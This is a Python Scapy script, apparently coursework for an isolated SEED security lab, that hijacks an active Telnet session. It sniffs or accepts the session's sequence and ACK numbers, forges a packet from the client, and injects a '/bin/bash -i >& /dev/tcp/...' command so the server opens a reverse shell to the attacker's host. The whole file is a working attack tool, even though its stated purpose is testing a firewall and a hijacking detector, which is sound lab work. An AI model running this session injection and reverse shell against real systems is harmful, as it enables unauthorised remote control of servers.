#!/usr/bin/env python3
"""Reverse shell via TCP session hijacking (TP2, task 4) — cenario reverse_shell.

Corre no atacante (tp4-atacante). Injeta numa sessao Telnet ativa (cliente ->
servidor) um comando que faz o servidor abrir uma reverse shell de volta para o
atacante. E a primeira etapa (hijack, pode disparar tcp_session_hijacking da
Pessoa 3); a segunda etapa e a ligacao de saida que a firewall deve conter.

Precisa dos numeros de sequencia/ACK atuais da sessao Telnet. Em `--auto`, o
programa escuta um pacote de dados da sessao e aprende seq/ack sozinho; caso
contrario, passa-os por argumento (capturados antes com tcpdump/Wireshark).

Uso (dentro do atacante), com uma sessao Telnet cliente->servidor aberta:
    # modo automatico: aprende seq/ack ao escutar a sessao
    python3 /ataques/reverse_shell/hijack_reverse_shell.py --auto \\
        --cliente 10.44.10.10 --servidor 10.44.30.10 --atacante 10.44.10.20

    # modo manual: seq/ack conhecidos
    python3 /ataques/reverse_shell/hijack_reverse_shell.py \\
        --cliente 10.44.10.10 --servidor 10.44.30.10 --atacante 10.44.10.20 \\
        --sport 47964 --seq 1538902300 --ack 1422604507

Precisa de privilegios de rede (NET_ADMIN/root). Lab isolado SEED apenas.
"""

import argparse
import datetime
import os
import sys

from scapy.all import IP, TCP, Raw, conf, send, sniff

# Enviar por socket IP em bruto evita o modo promiscuo que falha nalguns kernels
# ("Protocol not available"); o IP_HDRINCL mantem a origem forjada do cliente.
try:
    from scapy.all import L3RawSocket
    conf.L3socket = L3RawSocket
except Exception:
    pass
conf.sniff_promisc = 0


def agora():
    return datetime.datetime.now().strftime("%Y-%m-%dT%H:%M:%S")


def registar(texto):
    pasta = os.path.join(os.path.dirname(os.path.abspath(__file__)), "saida")
    os.makedirs(pasta, exist_ok=True)
    print(texto, flush=True)
    with open(os.path.join(pasta, "hijack.log"), "a", encoding="utf-8") as f:
        f.write(f"[{agora()}] {texto}\n")


def aprender_sessao(cliente, servidor):
    registar(f"A escutar a sessao Telnet {cliente} -> {servidor}:23 para aprender seq/ack...")
    captura = {}

    def ao_pacote(pkt):
        if TCP in pkt and pkt[IP].src == cliente and pkt[TCP].dport == 23 and Raw in pkt:
            captura["sport"] = pkt[TCP].sport
            captura["seq"] = pkt[TCP].seq + len(pkt[Raw].load)
            captura["ack"] = pkt[TCP].ack
            return True
        return False

    sniff(filter=f"tcp and host {cliente} and port 23", stop_filter=ao_pacote, timeout=60, store=False)
    if "seq" not in captura:
        registar("Nao foi possivel aprender a sessao (sem dados Telnet em 60 s).")
        sys.exit(1)
    return captura["sport"], captura["seq"], captura["ack"]


def main():
    p = argparse.ArgumentParser()
    p.add_argument("--cliente", default="10.44.10.10")
    p.add_argument("--servidor", default="10.44.30.10")
    p.add_argument("--atacante", default="10.44.10.20")
    p.add_argument("--porta", type=int, default=9090)
    p.add_argument("--sport", type=int)
    p.add_argument("--seq", type=int)
    p.add_argument("--ack", type=int)
    p.add_argument("--auto", action="store_true")
    args = p.parse_args()

    if args.auto or args.sport is None or args.seq is None or args.ack is None:
        sport, seq, ack = aprender_sessao(args.cliente, args.servidor)
    else:
        sport, seq, ack = args.sport, args.seq, args.ack

    comando = f"\n/bin/bash -i >& /dev/tcp/{args.atacante}/{args.porta} 0>&1\n"
    pkt = (IP(src=args.cliente, dst=args.servidor) /
           TCP(sport=sport, dport=23, flags="A", seq=seq, ack=ack) /
           Raw(load=comando))
    registar(f"A injetar comando de reverse shell na sessao (sport={sport}, seq={seq}, ack={ack})")
    send(pkt, verbose=0)
    registar(f"Comando injetado: reverse shell para {args.atacante}:{args.porta}. "
             f"Ouvir com listener.sh.")


if __name__ == "__main__":
    main()
